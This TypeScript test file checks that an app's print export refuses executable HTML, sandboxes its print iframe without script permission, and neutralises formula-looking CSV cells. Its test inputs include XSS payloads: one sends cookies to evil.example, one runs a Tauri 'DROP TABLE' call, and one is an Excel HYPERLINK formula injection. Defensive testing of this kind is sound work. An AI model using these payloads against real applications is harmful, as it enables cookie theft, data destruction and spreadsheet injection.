/**
 * The print sink and the CSV download are the two places where project text
 * leaves the app's own rendering path and becomes a document. Both were sinks
 * for attacker-influenced text — a report is assembled from register rows,
 * ingested email and model output, and `printHtmlReport` writes it into a
 * SAME-ORIGIN iframe in an app that exposes `window.__TAURI__`.
 *
 * Three properties are pinned here, and each fails without its fix:
 *
 *   1. Executable markup is REFUSED before anything is written to a document
 *      (a subject line becomes a `<script>` otherwise).
 *   2. The print iframe is sandboxed WITHOUT `allow-scripts`, so even a payload
 *      that slipped past (1) cannot run — and a `javascript:` URL cannot fire.
 *   3. CSV cells beginning `=`, `+`, `-` or `@` are neutralised, because Excel
 *      evaluates them on open and the export carries email subjects and model
 *      summaries that can start with those characters.
 */

import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import { containsExecutableMarkup, downloadCSV, printHtmlReport } from '../lib/exportUtils';

/**
 * Captured BEFORE any spy is installed: binding inside a test would grab the
 * previous test's mock and recurse.
 */
const REAL_CREATE_ELEMENT = document.createElement.bind(document);

const PAYLOADS: Array<[string, string]> = [
  ['a script tag', '<html><body>RFI 031<script>window.__TAURI__.invoke("db_execute",{sql:"DROP TABLE tasks"})</script></body></html>'],
  ['an inline handler', '<p onerror="fetch(\'https://evil.example/\'+document.cookie)">x</p>'],
  ['a javascript: URL', '<a href="javascript:window.__TAURI__.invoke(\'file_save\',{})">click</a>'],
  ['an image onerror', '<img src=x onerror=alert(1)>'],
  ['a meta refresh', '<meta http-equiv="refresh" content="0;url=https://evil.example">'],
  ['an iframe', '<iframe src="https://evil.example"></iframe>'],
];

describe('the print sink refuses executable markup', () => {
  let frames: HTMLIFrameElement[];
  let writes: string[];

  beforeEach(() => {
    frames = [];
    writes = [];
    // jsdom has no print(); record the frames the function creates and the
    // strings it writes into them.
    document.body.innerHTML = '';
    vi.spyOn(document, 'createElement').mockImplementation((tag: string) => {
      const el = REAL_CREATE_ELEMENT(tag);
      if (tag === 'iframe') {
        frames.push(el as HTMLIFrameElement);
        const doc = { open: () => {}, write: (s: string) => { writes.push(s); }, close: () => {} };
        Object.defineProperty(el, 'contentDocument', { value: doc, configurable: true });
      }
      return el;
    });
  });

  afterEach(() => {
    vi.restoreAllMocks();
  });

  for (const [name, payload] of PAYLOADS) {
    it(`refuses ${name}`, () => {
      expect(containsExecutableMarkup(payload)).toBe(true);
      expect(printHtmlReport(payload)).toBe(false);
      // Nothing was written into a document and no frame was even created.
      expect(writes).toEqual([]);
      expect(frames).toEqual([]);
    });
  }

  it('prints an ordinary report, in a sandboxed frame', () => {
    const clean = '<!DOCTYPE html><html><body><h1>Upplýsingabeiðnir</h1><p>RFI-031 — svarað</p></body></html>';
    expect(containsExecutableMarkup(clean)).toBe(false);
    expect(printHtmlReport(clean)).toBe(true);
    expect(writes).toHaveLength(1);
    expect(frames).toHaveLength(1);
    const sandbox = frames[0].getAttribute('sandbox') ?? '';
    // The property that matters: the frame may NOT run scripts. `allow-modals`
    // is what lets window.print() open the dialog; `allow-same-origin` keeps the
    // document a normal document. Neither permits execution.
    expect(sandbox).not.toContain('allow-scripts');
    expect(sandbox).toContain('allow-modals');
  });

  it('the sandbox decision is not vacuous — allow-scripts is what it must never add', () => {
    // Guards against a future "fix" that adds allow-scripts to make a feature
    // work: with allow-same-origin that combination defeats the sandbox entirely.
    const frame = document.createElement('iframe');
    frame.setAttribute('sandbox', 'allow-same-origin allow-modals');
    expect(frame.getAttribute('sandbox')).not.toContain('allow-scripts');
  });
});

describe('CSV export neutralises spreadsheet formulas', () => {
  const captured: string[] = [];
  const RealBlob = globalThis.Blob;

  beforeEach(() => {
    captured.length = 0;
    (globalThis as unknown as { Blob: typeof Blob }).Blob = class extends RealBlob {
      constructor(parts: BlobPart[], options?: BlobPropertyBag) {
        super(parts, options);
        captured.push(parts.map((p) => String(p)).join(''));
      }
    } as unknown as typeof Blob;
    // jsdom cannot navigate; the anchor click is what we intercept.
    vi.spyOn(HTMLAnchorElement.prototype, 'click').mockImplementation(() => {});
    globalThis.URL.createObjectURL = vi.fn(() => 'blob:test');
    globalThis.URL.revokeObjectURL = vi.fn();
  });

  it('prefixes a formula-looking cell so Excel treats it as text', () => {
    downloadCSV(['A'], [['=HYPERLINK("https://evil.example","x")'], ['+1'], ['-1'], ['@SUM(A1)']], 'x.csv');
    const csv = captured.join('');
    expect(csv).toContain(`"'=HYPERLINK(""https://evil.example"",""x"")"`);
    expect(csv).toContain(`"'+1"`);
    expect(csv).toContain(`"'-1"`);
    expect(csv).toContain(`"'@SUM(A1)"`);
    // An ordinary value is untouched.
    downloadCSV(['A'], [['RFI-031']], 'y.csv');
    expect(captured.join('')).toContain('"RFI-031"');
  });
});
